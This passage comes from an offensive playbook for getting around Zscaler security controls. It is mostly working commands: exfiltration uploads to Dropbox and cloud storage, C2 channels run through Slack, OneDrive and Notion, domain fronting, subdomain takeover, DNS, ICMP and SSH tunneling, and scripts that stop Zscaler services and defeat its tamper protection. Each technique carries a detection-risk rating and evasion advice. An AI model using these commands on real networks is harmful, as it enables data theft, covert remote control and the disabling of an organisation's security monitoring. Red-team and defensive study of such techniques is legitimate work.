# New-NetFirewallRule -DisplayName "Block PAC" -Direction Outbound -RemoteAddress (Resolve-DnsName pac.zscaler.net).IPAddress -Action Block

# 5. If using local DNS server, poison the PAC domain
# In your DNS server config, return NXDOMAIN for pac.zscaler.net
```

**Verification:** Browser should access internet directly. Check `ifconfig.me` for your real IP.

**Detection Risk:** MEDIUM — Client Connector (if installed) will likely re-enforce. In PAC-only deployments, Zscaler will see the user's traffic stop, which may trigger an alert. However, it looks similar to a network connectivity issue.

### 3b. SSL Inspection Bypass

#### 3b.1 Certificate-Pinned Applications

**Description:** Applications that implement certificate pinning cannot be SSL-inspected by Zscaler. Zscaler must bypass inspection for these apps, creating uninspected channels.

**Prerequisites:** Knowledge of which apps bypass SSL inspection.

**Steps:**
```bash
# Common applications/services that bypass Zscaler SSL inspection by default:
# (Zscaler maintains bypass lists for cert-pinned apps)

# Category: "SSL Inspection Bypass" in Zscaler includes:
# - Apple services (*.apple.com, *.icloud.com, *.mzstatic.com)
# - Banking/financial apps (varies by policy)
# - Healthcare applications
# - Certificate-pinned enterprise apps

# 1. Identify which sites bypass SSL inspection
for site in \
  apple.com icloud.com \
  dropbox.com \
  api.twitter.com \
  clients4.google.com \
  android.clients.google.com \
  outlook.office365.com; do
  
  issuer=$(echo | openssl s_client -connect $site:443 -servername $site 2>/dev/null | \
    openssl x509 -noout -issuer 2>/dev/null)
  
  if echo "$issuer" | grep -qi "zscaler\|$ORG_NAME"; then
    echo "[INSPECTED] $site"
  else
    echo "[NOT INSPECTED] $site — $issuer"
  fi
done

# 2. Use uninspected services as covert channels
# Example: If *.dropbox.com is not inspected, use Dropbox API for exfil
curl -X POST "https://content.dropboxapi.com/2/files/upload" \
  -H "Authorization: Bearer YOUR_TOKEN" \
  -H "Dropbox-API-Arg: {\"path\":\"/exfil/data.txt\"}" \
  -H "Content-Type: application/octet-stream" \
  --data-binary @sensitive_data.txt

# 3. Identify the SSL inspection bypass list in Zscaler admin portal
# If you have admin access, check:
# Administration → SSL Inspection → SSL Inspection Policy
# Look for "Do Not Inspect" rules and their conditions
```

**Verification:** `openssl s_client` shows original (non-Zscaler) certificate for bypassed sites.

**Detection Risk:** LOW — This is expected behavior for cert-pinned applications. Traffic to these services is normal. However, unusual data volumes to these services may trigger behavioral alerts.

#### 3b.2 Protocol-Level SSL Inspection Bypass

**Description:** Certain protocols and TLS features make SSL inspection difficult or impossible.

**Prerequisites:** Control over client-side configuration.

**Steps:**

**QUIC/HTTP3:**
```bash
# QUIC uses UDP port 443 — Zscaler typically blocks QUIC and forces HTTP/2 fallback
# However, if QUIC is not blocked, it bypasses SSL inspection

# Test if QUIC is allowed
curl --http3 https://www.google.com -v 2>&1 | head -20
# If this works with original (non-Zscaler) cert → QUIC bypasses inspection

# Force Chrome to use QUIC (if not blocked)
# chrome --enable-quic --quic-version=h3

# Many orgs block UDP 443 to prevent QUIC bypass
# Check: 
nmap -sU -p 443 your-server.com
```

**Encrypted Client Hello (ECH):**
```bash
# ECH encrypts the SNI in the TLS handshake
# Zscaler uses SNI to determine which certificate to present for MITM
# Without SNI visibility, Zscaler can't properly MITM the connection

# Test ECH support
# Firefox: about:config → network.dns.echconfig.enabled = true
# Chrome: chrome://flags/#encrypted-client-hello

# Set up a server with ECH support
# Your server needs ECH keys published in DNS (HTTPS record type)
dig TYPE65 your-domain.com  # HTTPS/SVCB record with ECH keys

# When ECH is active and working, the SNI visible to Zscaler will be
# the public name (often cloudflare-ech.com or similar), not your actual domain
# This makes it impossible for Zscaler to apply domain-specific policies

# Note: Zscaler may block ECH entirely or fall back to blocking unknown SNI
```

**ESNI (deprecated, predecessor to ECH):**
```bash
# Encrypted SNI was supported by Cloudflare but is now replaced by ECH
# Some older Zscaler deployments may not handle it well
# Firefox: about:config → network.security.esni.enabled = true

# Test: curl with DOH and ESNI to Cloudflare-enabled site
curl --doh-url https://cloudflare-dns.com/dns-query https://target.com
```

**Detection Risk:** MEDIUM — Blocking QUIC/ECH is common. If they're allowed, using them is normal browser behavior. If Zscaler is configured to block these, your attempts will fail and may log.

#### 3b.3 Client Certificate Authentication Bypass

**Description:** If a connection uses mutual TLS (mTLS/client certificates), the MITM proxy cannot complete the handshake unless it has the client's private key.

**Prerequisites:** A service that requires client certificate authentication.

**Steps:**
```bash
# 1. Set up your C2/exfil server with mTLS requirement
# Generate CA and client certificates
openssl req -x509 -newkey rsa:4096 -keyout ca-key.pem -out ca-cert.pem -days 365 -nodes \
  -subj "/CN=Internal CA"

openssl req -newkey rsa:4096 -keyout client-key.pem -out client-csr.pem -nodes \
  -subj "/CN=client"
  
openssl x509 -req -in client-csr.pem -CA ca-cert.pem -CAkey ca-key.pem \
  -CAcreateserial -out client-cert.pem -days 365

# 2. Configure your server to require client certs (nginx example)
cat >> /etc/nginx/sites-enabled/c2.conf << 'EOF'
server {
    listen 443 ssl;
    server_name your-c2.com;
    ssl_certificate /path/to/server-cert.pem;
    ssl_certificate_key /path/to/server-key.pem;
    ssl_client_certificate /path/to/ca-cert.pem;
    ssl_verify_client on;  # This forces mTLS
    # ... proxy/backend config
}
EOF

# 3. When Zscaler tries to MITM this connection:
#    - Client sends ClientHello
#    - Zscaler intercepts and presents its own cert
#    - Server requests client certificate
#    - Zscaler doesn't have the client cert → connection fails
#    - Zscaler should then bypass inspection for this connection
#    OR
#    - Zscaler blocks the connection entirely

# 4. Test from behind Zscaler
curl -v --cert client-cert.pem --key client-key.pem \
  --cacert server-ca-cert.pem https://your-c2.com/

# 5. If Zscaler bypasses (lets traffic through uninspected) → covert channel works
# If Zscaler blocks → this technique won't work for that deployment
```

**Verification:** Connection succeeds with original server cert (not Zscaler cert), and mTLS handshake completes.

**Detection Risk:** LOW-MEDIUM — mTLS connections are common in enterprise environments. The connection itself is unremarkable, but traffic to an unusual domain will be logged.

### 3c. Trusted Domain/Whitelisted Domain Abuse

#### 3c.1 Leveraging Your Purchased Domain

**Description:** Getting your controlled domain categorized as a legitimate business/trusted category in Zscaler's URL database, so traffic to it faces less scrutiny.

**Prerequisites:** A purchased domain, patience (categorization takes days/weeks).

**Steps:**
```bash
# 1. Check current categorization of your domain
# Use Zscaler's URL lookup tool
curl -s "https://sitereview.zscaler.com/" # Web interface for URL lookup
# Also check:
# https://sitereview.bluecoat.com/
# https://www.fortiguard.com/webfilter
# https://urlfiltering.paloaltonetworks.com/

# 2. Build domain reputation before the engagement
# a) Set up a legitimate-looking website (business site, blog, SaaS landing page)
# b) Get an SSL certificate (Let's Encrypt is fine, EV is better for reputation)
# c) Register with Google Search Console, Bing Webmaster
# d) Add legitimate DNS records (MX, SPF, DKIM, DMARC)
# e) Generate organic-looking traffic to the domain

# 3. Submit for categorization
# Zscaler URL lookup: https://sitereview.zscaler.com/
# Submit your domain as "Business" or "Information Technology" or "Corporate Marketing"
# Also submit to Symantec/Bluecoat, Fortinet, Palo Alto categorization

# 4. Set up your domain for dual-use
# Public-facing: legitimate website (categorization bait)
# Hidden endpoint: C2/exfil backend
# 
# Example nginx config:
cat > /etc/nginx/sites-enabled/dual-use.conf << 'NGINX'
server {
    listen 443 ssl;
    server_name your-domain.com;
    
    # Default: serve legitimate website
    location / {
        root /var/www/legit-site;
        index index.html;
    }
    
    # Hidden C2 endpoint (Cobalt Strike malleable C2 example)
    location /api/v2/status {
        proxy_pass http://127.0.0.1:8443;  # Cobalt Strike teamserver
    }
    
    location /api/v2/submit {
        proxy_pass http://127.0.0.1:8443;
    }
}
NGINX

# 5. Use subdomains for different purposes
# cdn.your-domain.com → C2 callbacks
# api.your-domain.com → Data exfiltration
# updates.your-domain.com → Payload delivery
# All categorized under the parent domain's reputation
```

**Verification:** Check categorization via Zscaler's URL lookup. Test that traffic to your domain passes through Zscaler without being blocked.

**Detection Risk:** LOW — Traffic to a properly categorized domain looks like normal business traffic. Higher risk if DLP catches patterns in the data.

#### 3c.2 Domain Fronting Through Trusted CDNs

**Description:** Domain fronting uses the disconnect between the SNI/Host header to route traffic through a trusted domain's CDN while actually reaching your server.

**Prerequisites:** CDN account (Azure, CloudFront, Fastly, etc.), understanding of which CDNs Zscaler trusts.

**Steps:**

**Azure CDN Domain Fronting:**
```bash
# 1. Create an Azure CDN profile and endpoint
# Azure portal → CDN → Create → Standard Microsoft tier
# Set origin to your C2 server IP/domain

# 2. Your CDN endpoint will be: your-endpoint.azureedge.net
# Azure CDN will route based on Host header, not SNI

# 3. Test domain fronting
# SNI = legitimate Azure domain (e.g., ajax.aspnetcdn.com)
# Host header = your CDN endpoint
curl -v "https://ajax.aspnetcdn.com/path" \
  -H "Host: your-endpoint.azureedge.net" \
  --resolve "ajax.aspnetcdn.com:443:$(dig +short ajax.aspnetcdn.com | head -1)"

# Note: Microsoft has been restricting domain fronting
# May need to use: *.azureedge.net as both SNI and Host
# Test thoroughly before relying on this

# 4. For Cobalt Strike, configure malleable C2 profile:
# set sample_name "azure_front";
# https-certificate {
#     set CN "*.azureedge.net";
# }
# http-stager {
#     set uri_x86 "/cdn/script.js";
#     set uri_x64 "/cdn/script.min.js";
#     client {
#         header "Host" "your-endpoint.azureedge.net";
#     }
# }
```

**CloudFront Domain Fronting:**
```bash
# 1. Create CloudFront distribution pointing to your C2 server
# AWS Console → CloudFront → Create Distribution
# Origin: your-c2-server.com
# Your distribution: d1234567890.cloudfront.net

# 2. Test domain fronting
# Use any *.cloudfront.net domain as the SNI
curl -v "https://d111111abcdef8.cloudfront.net/" \
  -H "Host: d1234567890.cloudfront.net"

# Note: AWS has restricted cross-distribution domain fronting
# You typically can only front within your own distribution now
# But the distribution domain itself (*.cloudfront.net) is usually trusted by Zscaler

# 3. Alternative: Use a legitimate high-reputation CloudFront domain
# Find CloudFront-hosted sites that are whitelisted in target's Zscaler
# These domains' SNI will pass Zscaler's URL filter
```

**Fastly:**
```bash
# Fastly is generally more permissive with domain fronting
# 1. Create a Fastly service pointing to your C2
# 2. Use any Fastly-hosted domain as the SNI
# Test:
curl -v "https://www.fastly.com/" \
  -H "Host: your-service.global.ssl.fastly.net"
```

**Detection Risk:** MEDIUM — Domain fronting itself is stealthy (Zscaler sees traffic to trusted CDN domains). However:
- Zscaler may inspect the Host header (especially in newer versions)
- JA3 fingerprints may not match expected CDN client behavior
- Some CDN providers are actively blocking domain fronting
- Zscaler has added specific domain fronting detection in recent updates

#### 3c.3 Using Whitelisted SaaS Platforms as C2 Channels

**Description:** Many orgs whitelist major SaaS platforms. Use their APIs as C2 channels.

**Prerequisites:** Accounts on target SaaS platforms.

**Microsoft OneDrive/SharePoint:**
```bash
# 1. Register an Azure AD application for Graph API access
# Get: client_id, client_secret, tenant_id

# 2. Get an access token
TOKEN=$(curl -s -X POST "https://login.microsoftonline.com/$TENANT_ID/oauth2/v2.0/token" \
  -d "client_id=$CLIENT_ID" \
  -d "client_secret=$CLIENT_SECRET" \
  -d "scope=https://graph.microsoft.com/.default" \
  -d "grant_type=client_credentials" | jq -r .access_token)

# 3. Upload C2 commands as files
echo "whoami" | curl -s -X PUT \
  "https://graph.microsoft.com/v1.0/drives/$DRIVE_ID/root:/c2/commands.txt:/content" \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: text/plain" \
  --data-binary @-

# 4. Download results
curl -s "https://graph.microsoft.com/v1.0/drives/$DRIVE_ID/root:/c2/results.txt:/content" \
  -H "Authorization: Bearer $TOKEN"

# 5. Tools that support O365/OneDrive C2:
# - GraphStrike (Cobalt Strike OneDrive C2)
# - Microsoft365 C2 channels in Mythic
# - Custom scripts using Microsoft Graph API
```

**Slack:**
```bash
# 1. Create a Slack app and get a bot token
SLACK_TOKEN="xoxb-your-bot-token"

# 2. Post C2 commands to a channel
curl -s -X POST "https://slack.com/api/chat.postMessage" \
  -H "Authorization: Bearer $SLACK_TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
    "channel": "C1234567890",
    "text": "'"$(echo 'whoami' | base64)"'"
  }'

# 3. Read responses from channel
curl -s "https://slack.com/api/conversations.history" \
  -H "Authorization: Bearer $SLACK_TOKEN" \
  -d "channel=C1234567890&limit=1"

# 4. Slack is almost always whitelisted in Zscaler
# Traffic to *.slack.com is categorized as "Business Use"

# Tools: Slackor (Slack C2 framework)
```

**Google Drive:**
```bash
# 1. Create a Google Cloud service account
# Download JSON key file

# 2. Use Google Drive API for C2
# Upload commands:
curl -s -X POST "https://www.googleapis.com/upload/drive/v3/files?uploadType=multipart" \
  -H "Authorization: Bearer $GTOKEN" \
  -F "metadata={\"name\":\"cmd.txt\"};type=application/json" \
  -F "file=@commands.txt;type=text/plain"

# 3. *.googleapis.com and *.google.com are almost universally trusted
```

**Notion:**
```bash
# 1. Create a Notion integration and get API key
NOTION_KEY="secret_your_key"

# 2. Create a page (or use existing) as C2 channel
curl -s -X PATCH "https://api.notion.com/v1/blocks/$BLOCK_ID/children" \
  -H "Authorization: Bearer $NOTION_KEY" \
  -H "Notion-Version: 2022-06-28" \
  -H "Content-Type: application/json" \
  -d '{
    "children": [{
      "type": "paragraph",
      "paragraph": {
        "rich_text": [{"text": {"content": "'"$(echo 'whoami' | base64)"'"}}]
      }
    }]
  }'

# 3. Read results from the page
curl -s "https://api.notion.com/v1/blocks/$BLOCK_ID/children" \
  -H "Authorization: Bearer $NOTION_KEY" \
  -H "Notion-Version: 2022-06-28"
```

**Detection Risk:** LOW — Traffic to these SaaS platforms is expected. DLP may catch data patterns but API calls to these services are normal. Use base64/encryption for payloads.

#### 3c.4 Abusing Cloud Storage Provider Trust

**Description:** Cloud storage URLs (*.blob.core.windows.net, *.s3.amazonaws.com, etc.) are often trusted/whitelisted. Use them for payload hosting and data exfiltration.

**Prerequisites:** Cloud storage accounts.

**Steps:**
```bash
# Azure Blob Storage
# 1. Create storage account and container
az storage container create --name payloads --account-name youraccount --public-access blob

# 2. Upload payloads
az storage blob upload --container-name payloads --file payload.exe \
  --name update.exe --account-name youraccount

# 3. Access URL (universally trusted):
# https://youraccount.blob.core.windows.net/payloads/update.exe

# AWS S3
# 1. Create bucket
aws s3 mb s3://your-bucket-name

# 2. Upload
aws s3 cp payload.exe s3://your-bucket-name/update.exe --acl public-read

# 3. Access URL:
# https://your-bucket-name.s3.amazonaws.com/update.exe

# Google Cloud Storage
# 1. Create bucket and upload
gsutil mb gs://your-bucket-name
gsutil cp payload.exe gs://your-bucket-name/update.exe
gsutil acl ch -u AllUsers:R gs://your-bucket-name/update.exe

# 3. Access URL:
# https://storage.googleapis.com/your-bucket-name/update.exe

# For exfiltration, reverse the flow:
# Upload data to storage from compromised endpoint
curl -X PUT "https://youraccount.blob.core.windows.net/exfil/data.bin?$SAS_TOKEN" \
  -H "x-ms-blob-type: BlockBlob" \
  --data-binary @sensitive-data.tar.gz

# S3 pre-signed URL for upload:
aws s3 presign s3://your-bucket/exfil/data.bin --expires-in 3600
# Give this URL to the implant for exfiltration
```

**Detection Risk:** LOW — Cloud storage URLs are categorized as trusted cloud services. Zscaler may not inspect content if cloud app categories are whitelisted. DLP is the main risk.

#### 3c.5 Subdomain Takeover of Whitelisted Domains

**Description:** If a whitelisted domain has dangling DNS records (CNAME to deprovisioned cloud resources), you can take over the subdomain and use it as a trusted channel.

**Prerequisites:** Whitelisted domains with CNAME vulnerabilities.

**Steps:**
```bash
# 1. Get list of whitelisted/bypassed domains from PAC file analysis
cat bypass_domains.txt

# 2. Check each domain for dangling CNAMEs
while read domain; do
  # Check all subdomains with common prefixes
  for sub in www cdn api dev staging test blog wiki mail app portal; do
    fqdn="$sub.$domain"
    cname=$(dig +short CNAME $fqdn 2>/dev/null)
    if [ -n "$cname" ]; then
      # Check if the CNAME target is available for takeover
      resolved=$(dig +short $cname 2>/dev/null)
      if [ -z "$resolved" ]; then
        echo "[POTENTIAL TAKEOVER] $fqdn → $cname (NXDOMAIN)"
      fi
    fi
  done
done < bypass_domains.txt

# 3. Common takeover targets:
# *.azurewebsites.net → Create Azure App Service with that name
# *.cloudfront.net → Create CloudFront distribution
# *.herokuapp.com → Create Heroku app
# *.s3.amazonaws.com → Create S3 bucket
# *.github.io → Create GitHub repo
# *.trafficmanager.net → Create Traffic Manager profile

# 4. Verify takeover
# For Azure:
az webapp create --resource-group myRG --plan myPlan \
  --name <target-subdomain-name>

# 5. Once taken over, you control a subdomain of a whitelisted domain
# All traffic to this subdomain passes through Zscaler uninspected or trusted
```

**Detection Risk:** LOW — The subdomain is part of a legitimate whitelisted domain. Traffic appears normal.

#### 3c.6 WebSocket Tunneling Through Whitelisted Domains

**Description:** WebSocket connections through whitelisted domains can tunnel arbitrary traffic. Many Zscaler deployments don't deeply inspect WebSocket frames after the initial HTTP upgrade.

**Prerequisites:** Control of a WebSocket server, whitelisted domain or CDN.

**Steps:**
```bash
# 1. Set up a WebSocket tunnel server
# Using chisel (excellent for this):
# On your server:
chisel server --port 443 --reverse --tls-key server.key --tls-cert server.crt

# On the compromised endpoint:
chisel client wss://your-whitelisted-domain.com:443 R:socks

# 2. If using CloudFlare (which proxies WebSockets):
# Point your domain through CloudFlare
# CloudFlare Workers can also relay WebSocket traffic
# Traffic to *.cloudflare.com or your CF-proxied domain is trusted

# 3. Using wstunnel:
# Server:
wstunnel server -r 0.0.0.0:443 --tls-certificate server.crt --tls-private-key server.key

# Client (from behind Zscaler):
wstunnel client -L socks5://127.0.0.1:1080 wss://your-domain.com:443

# 4. Using websockify + noVNC for remote access through Zscaler:
websockify --cert=server.pem --key=server.key 443 localhost:5900

# 5. Verify the tunnel works through Zscaler
# Traffic should show as HTTPS to your whitelisted domain
# WebSocket frames after upgrade are less likely to be inspected
```

**Detection Risk:** LOW-MEDIUM — Initial WebSocket upgrade is visible but common. Sustained connections with high data transfer may trigger behavioral alerts.

### 3d. Protocol-Based Bypass

#### 3d.1 DNS Tunneling

**Description:** DNS is frequently not proxied through ZIA, especially in Z-Tunnel 1.0 deployments. DNS tunneling encapsulates data in DNS queries, bypassing HTTP/S inspection entirely.

**Prerequisites:** DNS server under your control, domain with NS records pointing to your server.

**Steps:**

**Setup DNS Infrastructure:**
```bash
# 1. Configure your domain's DNS
# At your registrar, set NS records:
# tunnel.your-domain.com → NS → ns1.your-server.com
# ns1.your-server.com → A → your-server-ip

# 2. Verify DNS delegation
dig NS tunnel.your-domain.com
dig @your-server-ip test.tunnel.your-domain.com
```

**Using iodine:**
```bash
# Server setup:
iodined -f -c -P "secretpassword" -n your-server-ip 10.0.0.1/24 tunnel.your-domain.com

# Client (from behind Zscaler):
iodine -f -P "secretpassword" -r tunnel.your-domain.com

# This creates a tun0 interface with IP 10.0.0.x
# All traffic through this interface tunnels via DNS

# Verify tunnel:
ping 10.0.0.1  # Should reach server through DNS tunnel

# Route traffic through tunnel:
# Set up SSH SOCKS proxy through the DNS tunnel
ssh -D 1080 -N user@10.0.0.1
# Then use SOCKS proxy for all traffic

# Performance tuning:
# Use -T CNAME or -T NULL for better throughput
iodine -f -P "secretpassword" -T CNAME -r tunnel.your-domain.com
```

**Using dnscat2:**
```bash
# Server:
ruby dnscat2.rb tunnel.your-domain.com --secret=sharedsecret --security=authenticated

# Client:
./dnscat --secret=sharedsecret tunnel.your-domain.com

# dnscat2 provides:
# - Interactive shell
# - File upload/download
# - Port forwarding
# - Multiple sessions

# In dnscat2 server console:
# session -i 1          # Interact with session
# shell                 # Get a shell
# download /etc/passwd  # Download files
# listen 4444 127.0.0.1:22  # Port forward
```

**Using dns2tcp:**
```bash
# Server (/etc/dns2tcpd.conf):
cat > /etc/dns2tcpd.conf << 'EOF'
listen = 0.0.0.0
port = 53
user = nobody
chroot = /tmp
domain = tunnel.your-domain.com
resources = ssh:127.0.0.1:22, http:127.0.0.1:3128
EOF
dns2tcpd -f /etc/dns2tcpd.conf

# Client:
dns2tcpc -r ssh -z tunnel.your-domain.com -l 2222 -d 2
ssh -p 2222 user@127.0.0.1
```

**Verification:**
```bash
# First, verify DNS queries reach your server (not going through Zscaler DNS)
# On your DNS server, watch for incoming queries:
tcpdump -i eth0 port 53 -n

# On client, trigger a query:
nslookup test123.tunnel.your-domain.com

# If you see the query on your server → DNS is not proxied through ZIA → tunnel will work
# If you DON'T see the query → DNS goes through Zscaler DNS Control → may still work
#   but Zscaler may detect/block DNS tunneling patterns
```

**Detection Risk:** MEDIUM — Zscaler has DNS tunneling detection capabilities, but only if DNS Control/DNS Gateway is enabled. Key indicators Zscaler looks for:
- High volume of DNS queries to a single domain
- Long subdomain labels (data encoded in query names)
- TXT/NULL/CNAME record types with large responses
- Entropy analysis of query names

Mitigation: Use low-and-slow DNS queries, shorter labels, and mix with legitimate DNS traffic.

#### 3d.2 ICMP Tunneling

**Description:** ICMP (ping) packets are often allowed through firewalls and are not inspected by ZIA. Data can be encapsulated in ICMP echo/reply payloads.

**Prerequisites:** ICMP allowed outbound, server with raw socket access.

**Steps:**
```bash
# Using ptunnel-ng (updated ptunnel):
# Server:
ptunnel-ng -r your-server-ip -R22

# Client (from behind Zscaler):
ptunnel-ng -p your-server-ip -l 2222 -r 127.0.0.1 -R 22

# Connect through the tunnel:
ssh -p 2222 user@127.0.0.1

# Using hans (IP over ICMP):
# Server:
hans -s 10.0.0.1 -p password

# Client:
hans -c your-server-ip -p password

# This creates a tun interface — full IP tunnel over ICMP
# Route traffic through it or use SSH as SOCKS proxy

# Test if ICMP is allowed:
ping -c 3 your-server-ip
# If ping works, ICMP tunneling is viable
# Also test large ICMP packets:
ping -c 1 -s 1400 your-server-ip
# Tunneling needs larger payloads — if large pings are blocked, adjust MTU
```

**Detection Risk:** LOW-MEDIUM — ICMP is rarely deeply inspected. However, sustained high-volume ICMP traffic to a single host is unusual. Cloud Firewall may log or block it.

#### 3d.3 SSH Tunneling Over Allowed Ports

**Description:** If SSH (port 22) or any other port is allowed through Zscaler Cloud Firewall, use SSH tunneling for full traffic bypass.

**Prerequisites:** SSH access to an external server, port 22 or alternative port allowed outbound.

**Steps:**
```bash
# 1. Test if SSH is allowed
ssh -v -o ConnectTimeout=5 user@your-server.com 2>&1 | head -20

# If port 22 is blocked, try common allowed ports:
for port in 443 80 8080 8443 53; do
  timeout 5 ssh -p $port -o ConnectTimeout=3 user@your-server.com "echo PORT_$port_WORKS" 2>/dev/null
  [ $? -eq 0 ] && echo "Port $port: SSH works" || echo "Port $port: blocked"
done

# 2. Set up SSH on port 443 on your server (looks like HTTPS)
# /etc/ssh/sshd_config:
# Port 443
# ListenAddress 0.0.0.0

# 3. SOCKS proxy through SSH
ssh -D 1080 -N -f user@your-server.com -p 443

# 4. Dynamic port forwarding — all traffic through SOCKS
# Configure applications to use SOCKS5 proxy at 127.0.0.1:1080
proxychains4 curl https://example.com
# Or configure browser SOCKS proxy

# 5. Full tunnel with sshuttle (VPN over SSH):
sshuttle -r user@your-server.com:443 0.0.0.0/0 --dns

# 6. SSH over HTTP/S proxy (if SSH is blocked but HTTPS is allowed):
# Use corkscrew or ncat as ProxyCommand
# ~/.ssh/config:
# Host your-server
#   ProxyCommand corkscrew gateway.zscaler.net 80 %h %p
#   Port 443
ssh -o "ProxyCommand=ncat --proxy gateway.zscaler.net:80 --proxy-type http %h %p" \
  user@your-server.com -p 443

# 7. SSH over WebSocket (if WebSocket is allowed):
# Use websocat on server:
websocat -s 443 --pkcs12-der server.p12 ws-l: tcp:127.0.0.1:22
# Client:
ssh -o "ProxyCommand=websocat wss://your-server.com:443" user@localhost
```

**Detection Risk:** MEDIUM — SSH on port 443 generates different TLS fingerprints than HTTPS. Zscaler may detect SSH protocol signatures even on standard ports. Using SSH over WebSocket or HTTP CONNECT is stealthier.

#### 3d.4 HTTP/2 and QUIC Abuse

```bash
# HTTP/2 connection coalescing can be abused
# If two domains resolve to the same IP and share a wildcard cert,
# HTTP/2 allows sending requests for domain B over domain A's connection

# 1. Set up your server with HTTP/2 and a cert covering multiple domains
# Use a wildcard cert: *.your-domain.com

# 2. Configure ALPN for HTTP/2
# nginx:
# listen 443 ssl http2;

# 3. QUIC/HTTP3 bypass (if UDP 443 is not blocked):
# Set up QUIC on your server (using nginx with quic support, or caddy)
# Client test:
curl --http3 https://your-domain.com/api/c2

# 4. If Zscaler blocks QUIC (UDP 443), it may not block UDP on other ports
# Test non-standard UDP ports:
for port in 8443 4443 53 123 500; do
  nc -u -z -w3 your-server.com $port 2>/dev/null && \
    echo "UDP $port: open" || echo "UDP $port: blocked"
done
```

#### 3d.5 IPv6 Bypass

**Description:** Some Zscaler deployments only inspect IPv4 traffic. If IPv6 is available, it may bypass ZIA entirely.

**Steps:**
```bash
# 1. Check if IPv6 is available
ip -6 addr show
ping6 -c 3 ipv6.google.com

# 2. Check if Zscaler intercepts IPv6
curl -6 -sI https://ipv6.google.com | grep -i zscaler

# 3. If IPv6 is not intercepted:
# Set up your C2 server with IPv6
# AAAA record: c2.your-domain.com → 2001:db8::1

# 4. Force IPv6 connections from implant
curl -6 https://c2.your-domain.com/beacon

# 5. Check if Client Connector handles IPv6 tunneling
# Z-Tunnel 2.0 should handle IPv6, but some configurations may not
# Test by accessing an IPv6-only host
```

**Detection Risk:** LOW — If Zscaler doesn't inspect IPv6, there's no logging of this traffic in Zscaler at all.

#### 3d.6 CONNECT Method Abuse

```bash
# The HTTP CONNECT method creates a TCP tunnel through the proxy
# Zscaler should inspect CONNECT tunnels, but edge cases exist

# 1. Test CONNECT to non-standard ports
for port in 22 3389 5900 8080 8443; do
  curl -v --proxy "http://gateway.zscaler.net:80" \
    --proxytunnel \
    "https://your-server.com:$port" 2>&1 | head -10
  echo "---"
done

# 2. If CONNECT to non-standard ports works:
# Use proxychains through Zscaler's own proxy
# /etc/proxychains4.conf:
# http gateway.zscaler.net 80
proxychains4 ssh user@your-server.com

# 3. CONNECT to SSH:
ssh -o "ProxyCommand=nc -X connect -x gateway.zscaler.net:80 %h %p" \
  user@your-server.com
```

### 3e. Client Connector Bypass/Disable

#### 3e.1 Disabling Client Connector Services

**Description:** Stopping Zscaler services removes traffic enforcement from the endpoint.

**Prerequisites:** Local admin privileges.

**Steps:**

**Windows:**
```powershell
# Check tamper protection status first
sc query ZSATunnelService
sc qc ZSATunnelService  # Check service configuration

# Attempt to stop services (may fail with tamper protection)
net stop ZSATunnelService
net stop ZSAService

# If tamper protection blocks service stop:
# Method 1: Kill the process (may require SYSTEM)
taskkill /F /IM ZSATunnelService.exe
taskkill /F /IM ZSAService.exe
taskkill /F /IM ZSATray.exe

# Method 2: Disable services via registry (requires reboot)
reg add "HKLM\SYSTEM\CurrentControlSet\Services\ZSATunnelService" /v Start /t REG_DWORD /d 4 /f
reg add "HKLM\SYSTEM\CurrentControlSet\Services\ZSAService" /v Start /t REG_DWORD /d 4 /f

# Method 3: Rename service binary (requires SYSTEM + file ownership)
takeown /f "C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe"
icacls "C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe" /grant administrators:F
rename "C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe" "ZSATunnelService.exe.bak"

# Method 4: Use WFP (Windows Filtering Platform) to block Zscaler's tunnel
# This is advanced — Zscaler uses WFP for packet filtering in Z-Tunnel 2.0
# Remove Zscaler's WFP filters:
netsh wfp show filters
# Identify Zscaler filter GUIDs and remove them

# Method 5: PSExec to run as SYSTEM
psexec -s -i cmd.exe
# Then stop services from SYSTEM context
net stop ZSATunnelService
```

**macOS:**
```bash
# Unload Zscaler launch daemons
sudo launchctl unload /Library/LaunchDaemons/com.zscaler.tunnel.plist
sudo launchctl unload /Library/LaunchDaemons/com.zscaler.service.plist

# Kill processes
sudo killall -9 ZscalerTunnel
sudo killall -9 ZscalerService

# Remove from startup
sudo rm /Library/LaunchDaemons/com.zscaler.tunnel.plist
sudo rm /Library/LaunchDaemons/com.zscaler.service.plist

# Alternatively, block Zscaler's network extension
# System Preferences → Network → Zscaler → disconnect
```

**Linux:**
```bash
# Stop services
sudo systemctl stop zscaler
sudo systemctl disable zscaler

# Kill processes
sudo pkill -9 -f zscaler

# Remove from startup
sudo rm /etc/systemd/system/zscaler.service
sudo systemctl daemon-reload
```

**Verification:** `curl -s ifconfig.me` returns your real IP (not Zscaler ZEN IP). No Zscaler headers in HTTP responses.

**Detection Risk:** HIGH — Zscaler admin portal immediately shows the user as "disconnected." This triggers alerts in most deployments. The client will also attempt to restart services automatically.

#### 3e.2 Tamper Protection Bypass

**Description:** Zscaler's tamper protection prevents users from disabling or uninstalling the Client Connector. Bypassing it requires creative approaches.

**Steps:**

```powershell
# 1. Check tamper protection level
# Registry check:
reg query "HKLM\SOFTWARE\Zscaler Inc.\Zscaler" /v TamperProtection 2>nul

# 2. Method: Boot into Safe Mode
# Zscaler services may not start in Safe Mode
# Windows: msconfig → Boot → Safe Boot → Minimal
# Reboot → Disable/remove Zscaler → Reboot normally

# 3. Method: Use a different OS
# Boot from a USB Linux distro
# Mount the Windows drive
# Rename/delete Zscaler binaries
# Modify registry hive files to disable services

# 4. Method: DLL sideloading/injection
# If Zscaler loads DLLs from writable locations, you can inject
# your own DLL that hooks and disables enforcement
# Check loaded DLLs:
# Process Monitor → Filter by ZSATunnelService.exe → DLL loads

# 5. Method: Firewall rules (block Zscaler's outbound)
# Block Zscaler from reaching its cloud — tunnel fails, traffic goes direct
netsh advfirewall firewall add rule name="Block Zscaler" dir=out program="C:\Program Files\Zscaler\ZSATunnel\ZSATunnelService.exe" action=block

# 6. Method: Block Zscaler IPs at the host firewall
# Get Zscaler IP ranges and block them:
netsh advfirewall firewall add rule name="Block ZEN" dir=out remoteip=165.225.0.0/16 action=block
netsh advfirewall firewall add rule name="Block ZEN2" dir=out remoteip=104.129.192.0/20 action=block
netsh advfirewall firewall add rule name="Block ZEN3" dir=out remoteip=136.226.0.0/16 action=block

